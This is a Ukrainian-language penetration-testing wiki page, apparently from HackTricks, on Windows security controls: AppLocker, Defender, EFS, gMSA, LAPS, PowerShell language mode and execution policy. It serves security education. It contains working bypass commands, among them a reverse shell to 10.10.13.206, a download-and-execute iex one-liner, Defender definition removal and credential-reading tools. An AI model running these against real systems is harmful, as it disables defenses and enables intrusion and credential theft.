# <span class="translation-source-anchor" id="windows-security-controls"></span>Засоби безпеки Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Політика AppLocker

Білий список застосунків — це перелік схвалених програм або виконуваних файлів, яким дозволено бути в системі та запускатися в ній. Його мета — захистити середовище від шкідливого програмного забезпечення та несхвалених програм, що не відповідають конкретним потребам організації.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) — це **рішення Microsoft для створення білих списків застосунків** , яке надає системним адміністраторам контроль над тим, **які застосунки та файли можуть запускати користувачі**. Він забезпечує **детальний контроль** над виконуваними файлами, сценаріями, файлами інсталятора Windows, DLL, упакованими програмами та інсталяторами упакованих програм.\
Організації часто **блокують cmd.exe і PowerShell.exe** та забороняють запис до певних каталогів, **але все це можна обійти**.

### <span class="translation-source-anchor" id="check"></span>Перевірка

Перевірте, які файли/розширення внесено до чорного/білого списку:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` перевіряє файли-кандидати для певного користувача відповідно до політики AppLocker. Перевірте обліковий запис, маркер якого використовуватиметься для запуску корисного навантаження, адже правила можуть застосовуватися до користувачів або груп; `Get-AppLockerFileInformation` також стане в пригоді для перегляду шляху, хешу та метаданих видавця, за якими можуть зіставлятися правила.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Перш ніж вважати, що відхилений результат перевірки свідчить про фактичне блокування, перегляньте **ефективний режим застосування правил для цієї колекції** та стан служби «Ідентифікація програм». `AuditOnly` перевіряє правила, але все одно дозволяє виконання, а `NotConfigured` не означає, що колекцію вимкнено, якщо вона містить правила.<sup>[[7]](#references)</sup> Зупинена служба `AppIDSvc` унеможливлює застосування AppLocker.<sup>[[9]](#references)</sup> Ці перевірки дають змогу відрізнити фактичний обхід від політики, яка ніколи не блокувала файл. фактичний обхід від політики, яка ніколи не блокувала файл.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Для контрольованої перевірки виконання порівняйте записи в журналі подій AppLocker: **8003/8006** означають, що EXE/DLL або сценарій/MSI було б заблоковано в режимі аудиту; **8004/8007** означають, що файл справді заблоковано. Перевіряйте той самий тип файлу та обліковий запис, які використовуватимуться під час запланованого запуску.<sup>[[8]](#references)</sup>

У цьому розділі реєстру містяться конфігурації та політики, застосовані AppLocker, що дає змогу переглянути поточний набір правил, чинних у системі:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Обхід

- Корисні **доступні для запису папки** для обходу політики AppLocker: якщо AppLocker дозволяє виконання будь-яких файлів у `C:\Windows\System32` або `C:\Windows`, є **доступні для запису папки** , які можна використати, щоб **обійти її**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Також для обходу AppLocker можуть стати в пригоді поширені **довірені** двійкові файли [**«LOLBAS»**](https://lolbas-project.github.io/).
- **Недбало написані правила також можна обійти**
  - Наприклад, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** можна будь-де створити **папку з назвою `allowed`** , і доступ до неї буде дозволено.
  - Організації також часто зосереджуються на **блокуванні виконуваного файла `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, але забувають про **інші** [**розташування виконуваних файлів PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), як-от `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` або `PowerShell_ISE.exe`.
- **Застосування правил до DLL майже ніколи не вмикають** через додаткове навантаження на систему та обсяг тестування, необхідного, щоб переконатися, що нічого не зламається. Тож використання **DLL як бекдорів допоможе обійти AppLocker**.
- Ви можете використовувати [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) або [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), щоб **виконувати код Powershell** у будь-якому процесі та обходити AppLocker. Докладніше: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Сховище облікових даних

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Диспетчер облікових записів безпеки (SAM)

Локальні облікові дані містяться в цьому файлі, паролі зберігаються у вигляді хешів.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Локальна служба безпеки (LSA) — LSASS

**Облікові дані** (у вигляді хешів) **зберігаються** в **пам’яті** цієї підсистеми для підтримки єдиного входу (Single Sign-On).\
**LSA** керує локальною **політикою безпеки** (політикою паролів, дозволами користувачів тощо), **автентифікацією**, **токенами доступу** тощо.\
LSA **перевіряє** надані облікові дані у файлі **SAM** (для локального входу) та **взаємодіє** з **контролером домену** , щоб автентифікувати користувача домену.

**Облікові дані** **зберігаються** у **процесі LSASS**: квитки Kerberos, хеші NT і LM, паролі, які легко розшифрувати.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Секрети LSA

LSA може зберігати на диску деякі облікові дані:

- Пароль облікового запису комп’ютера в Active Directory (недоступний контролер домену).
- Паролі облікових записів служб Windows
- Паролі для запланованих завдань
- Інше (паролі застосунків IIS тощо)

### NTDS.dit

Це база даних Active Directory. Вона наявна лише на контролерах домену.

## <span class="translation-source-anchor" id="defender"></span>Захисник

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) — це антивірус, доступний у Windows 10 і Windows 11, а також у версіях Windows Server. Він **блокує** поширені інструменти для тестування на проникнення, як-от **`WinPEAS`**. Однак існують способи **обійти ці засоби захисту**.

### <span class="translation-source-anchor" id="check-1"></span>Перевірка

Щоб перевірити **стан** **Defender** , можна виконати командлет PS **`Get-MpComputerStatus`** (перевірте значення **`RealTimeProtectionEnabled`** , щоб дізнатися, чи захист активний):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Для переліку його параметрів також можна виконати:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Шифрована файлова система (EFS)

EFS захищає файли за допомогою шифрування, використовуючи **симетричний ключ** , відомий як **ключ шифрування файлу (FEK)**. Цей ключ шифрується за допомогою **відкритого ключа** користувача та зберігається в метаданих NTFS-файлу `$EFS` (`$LOGGED_UTILITY_STREAM`), а **не** в звичайному альтернативному потоці даних `$DATA`.<sup>[[10]](#references)</sup> Коли потрібно виконати дешифрування, відповідний **закритий ключ** цифрового сертифіката користувача розшифровує FEK. Налаштований агент відновлення даних (DRA) має окрему зашифровану копію FEK у полі відновлення даних.<sup>[[13]](#references)</sup>

**Сценарії дешифрування без ініціації з боку користувача** :

- Під час переміщення файлів або папок до файлової системи без підтримки EFS, наприклад [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), вони автоматично розшифровуються.
- Зашифровані файли, надіслані мережею за протоколом SMB/CIFS, розшифровуються перед передаванням.

Цей метод шифрування забезпечує **прозорий доступ** власника до зашифрованих файлів. Однак проста зміна пароля власника та вхід до системи не дасть змоги розшифрувати їх.

**Основні висновки**:

- EFS використовує симетричний FEK, зашифрований відкритим ключем користувача.
- Для дешифрування використовується закритий ключ користувача, щоб отримати доступ до FEK.
- Автоматичне дешифрування відбувається за певних умов, наприклад під час копіювання до FAT32 або передавання мережею.
- Власник може отримати доступ до зашифрованих файлів без додаткових дій.

### <span class="translation-source-anchor" id="check-efs-info"></span>Перевірка відомостей про EFS

Не робіть висновок про використання EFS на підставі `%APPDATA%\Microsoft\Protect`: там зберігаються головні ключі DPAPI для багатьох функцій Windows.<sup>[[19]](#references)</sup> Натомість перевірте зашифрований файл командою `cipher /c "C:\path\file"`, щоб переглянути сертифікати користувача та відновлення. Команди `cipher /e` і `cipher /d` шифрують і розшифровують файли для суб’єкта, який має відповідний закритий ключ.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Розшифрування файлів EFS

Якщо команда `cipher /c` показує сертифікат відновлення, а у вас є його **відповідний закритий ключ DRA** у файлі PFX, імпортуйте цей PFX до сховища сертифікатів поточного користувача, а потім розшифруйте файл.<sup>[[11]](#references)[[12]](#references)</sup> Щойно створений сертифікат DRA не може розшифрувати старіші файли: його відкритий ключ мав бути включений під час шифрування файлу. Доступ через ACL NTFS або лише скидання пароля облікового запису не надають потрібного закритого ключа.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Отримання повноважень SYSTEM

Для цього підходу потрібно, щоб **користувач-жертва** мав **запущений** **процес** на хості. Якщо це так, із сеансу `meterpreter` можна видати себе за токен процесу користувача (`impersonate_token` з `incognito`). Або можна `migrate` до процесу користувача.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Знання пароля користувача

Mimikatz може імпортувати сертифікат і закритий ключ користувача, а потім використовувати їх для розшифрування файлів, захищених EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Керовані групові облікові записи служб (gMSA)

Microsoft розробила **керовані групові облікові записи служб (gMSA)** , щоб спростити керування обліковими записами служб в ІТ-інфраструктурах. На відміну від традиційних облікових записів служб, для яких часто ввімкнено параметр «**Термін дії пароля не обмежено**», gMSA забезпечують безпечніше та зручніше рішення:

- **Автоматичне керування паролем**: gMSA використовують складний пароль завдовжки 240 байтів, який зазвичай змінюється кожні 30 днів. Контролери домену створюють його на основі матеріалу ключа KDS, усуваючи потребу в ручному оновленні пароля.<sup>[[16]](#references)[[20]](#references)</sup>
- **Підвищена безпека**: ці облікові записи захищені від блокування, і їх не можна використовувати для інтерактивного входу, що підвищує їхню безпеку.
- **Підтримка кількох вузлів**: gMSA можна використовувати на кількох вузлах, що робить їх ідеальними для служб, які працюють на кількох серверах.
- **Підтримка запланованих завдань**: на відміну від керованих облікових записів служб, gMSA підтримують запуск запланованих завдань.
- **Спрощене керування SPN**: система автоматично оновлює ім’я суб’єкта-служби (SPN), коли змінюються дані sAMaccount комп’ютера або його DNS-ім’я, спрощуючи керування SPN.

Контролер домену формує атрибут LDAP _**msDS-ManagedPassword**_ під час читання на основі матеріалу пароля, отриманого з KDS; це значення не є окремо збереженим паролем. Зазвичай він змінюється кожні 30 днів.<sup>[[20]](#references)</sup> Повернений [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) — це **не зашифрований пароль**: його поле `CurrentPassword` містить пароль у відкритому вигляді.<sup>[[14]](#references)</sup> Доступ перевіряється за атрибутом `msDS-GroupMSAMembership`, тому це стосується будь-якого суб’єкта, якому надано права на отримання пароля, а не лише адміністраторів чи вузлів служб.<sup>[[15]](#references)</sup> LDAP-з’єднання має забезпечувати конфіденційність, наприклад за допомогою LDAPS або ущільнення SASL.<sup>[[20]](#references)</sup>

Щоб дізнатися про виведення пароля в автономному режимі після розкриття кореневого ключа KDS, див. [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Цей пароль можна прочитати за допомогою [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Докладніше в цій публікації**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Також перегляньте цю [вебсторінку](https://cube0x0.github.io/Relaying-for-gMSA/), щоб дізнатися, як виконати **ретрансляційну атаку NTLM** для **читання** **пароля** **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Під час переліку розрізняйте **застарілу Microsoft LAPS** і вбудовану реалізацію **Windows LAPS** . Windows LAPS постачалася в оновленнях Windows від 11 квітня 2023 року та може зберігати резервну копію пароля керованого локального адміністратора в **Windows Server Active Directory** або **Microsoft Entra ID**. У розгортаннях, інтегрованих з AD, вона також може шифрувати паролі, зберігати зашифровану історію паролів і керувати паролем DSRM контролера домену. Завантажуваний застарілий MSI не підтримується в новіших версіях Windows, хоча Windows LAPS може працювати в режимі емуляції застарілої версії.<sup>[[6]](#references)</sup>

Оскільки застарілі Microsoft LAPS і Windows LAPS — це окремі реалізації, визначте, яку саме розгорнуто, перш ніж застосовувати атаки, специфічні для атрибутів або командлетів. На пов’язаній сторінці описано виявлення, перерахування ACL, отримання даних, зміну строку дії та офлайн-відновлення, не дублюючи тут ці процедури.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Режим обмеженої мови PowerShell

[**Режим обмеженої мови**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) PowerShell **обмежує доступ до багатьох можливостей** , потрібних для ефективного використання PowerShell, зокрема блокує об’єкти COM, дозволяє використовувати лише схвалені типи .NET, робочі процеси на основі XAML, класи PowerShell тощо.

### <span class="translation-source-anchor" id="check-2"></span>**Перевірка**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Обхід

`powershell.exe -Version 2` — застарілий спосіб зниження версії, доступний лише на вузлах, де встановлено додатковий компонент — рушій PowerShell 2. Його більше не включено до оновлених Windows 11 24H2 або Windows Server 2025; не вважайте це актуальним способом обходу CLM.<sup>[[17]](#references)</sup> За використання засобів контролю програм PowerShell запускає недовірений код в обмеженому мовному режимі, тоді як сценарії, довірені згідно з політикою, можуть виконуватися в повному мовному режимі.<sup>[[18]](#references)</sup>

Для старіших конфігурацій можна скористатися [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Щоб скомпілювати його, можливо, знадобиться**  **** _**Додати посилання**_ -> _Огляд_ ->_Огляд_ -> додати `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` і **змінити цільову платформу проєкту на .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Безпосередній обхід:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Зворотна оболонка:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Можна скористатися [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) або [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), щоб **виконати код Powershell** у будь-якому процесі й обійти обмежений режим. Докладніше: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Політика виконання PS

За замовчуванням встановлено значення **restricted.** Основні способи обійти цю політику:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Докладніше можна дізнатися [тут](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Інтерфейс постачальника підтримки безпеки (SSPI)

Це API, який можна використовувати для автентифікації користувачів.

SSPI відповідає за вибір відповідного протоколу для двох машин, які мають обмінюватися даними. Для цього перевагу надають Kerberos. Далі SSPI узгоджує протокол автентифікації, який буде використано; ці протоколи автентифікації називаються постачальниками підтримки безпеки (SSP), вони містяться на кожній машині Windows у вигляді DLL, і обидві машини мають підтримувати один і той самий протокол, щоб мати змогу обмінюватися даними.

### <span class="translation-source-anchor" id="main-ssps"></span>Основні SSP

- **Kerberos**: рекомендований варіант
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** і **NTLMv2**: з міркувань сумісності
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: вебсервери та LDAP, пароль у вигляді хешу MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL і TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: використовується для узгодження протоколу (Kerberos або NTLM; за замовчуванням — Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Під час узгодження може пропонуватися кілька методів або лише один.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — контроль облікових записів користувачів

[Контроль облікових записів користувачів (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) — це функція, яка вмикає **запит на підтвердження дій із підвищеними привілеями**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Обхід AppLocker і режиму обмеженої мови PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Як розшифрувати файли EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Ретрансляція для gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 способів обійти політику виконання PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Використання командлетів Windows PowerShell для AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Огляд Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Робота з правилами AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Використання перегляду подій з AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Процеси AppLocker і взаємодія з ними](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Потоки файлів (локальні файлові системи)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Команда Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Команда Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Створення резервної копії закритого ключа агента відновлення EFS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Атрибут ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Керовані групові службові облікові записи](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Функції, вилучені з клієнтської версії Windows](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Захист PowerShell за допомогою App Control](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Подія 4693 і головні ключі DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Структура msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
